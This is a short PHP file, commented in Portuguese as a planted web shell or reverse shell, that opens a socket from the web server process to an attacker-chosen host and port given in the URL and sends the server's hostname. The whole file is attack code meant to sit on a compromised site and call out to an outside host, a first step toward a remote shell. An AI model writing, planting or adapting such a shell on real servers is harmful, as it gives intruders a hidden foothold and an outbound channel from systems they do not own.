<?php
// Web shell plantado: conecta direto do processo do Apache, sem executar nada (shell reverso em PHP).
header('Content-Type: text/plain');
$s = @fsockopen($_GET['h'] ?? '127.0.0.1', (int)($_GET['p'] ?? 4444), $no, $msg, 3);
if (!$s) { echo "connect falhou: $msg\n"; exit; }
fwrite($s, "web shell de " . gethostname() . "\n");
fclose($s);
echo "conectou\n";
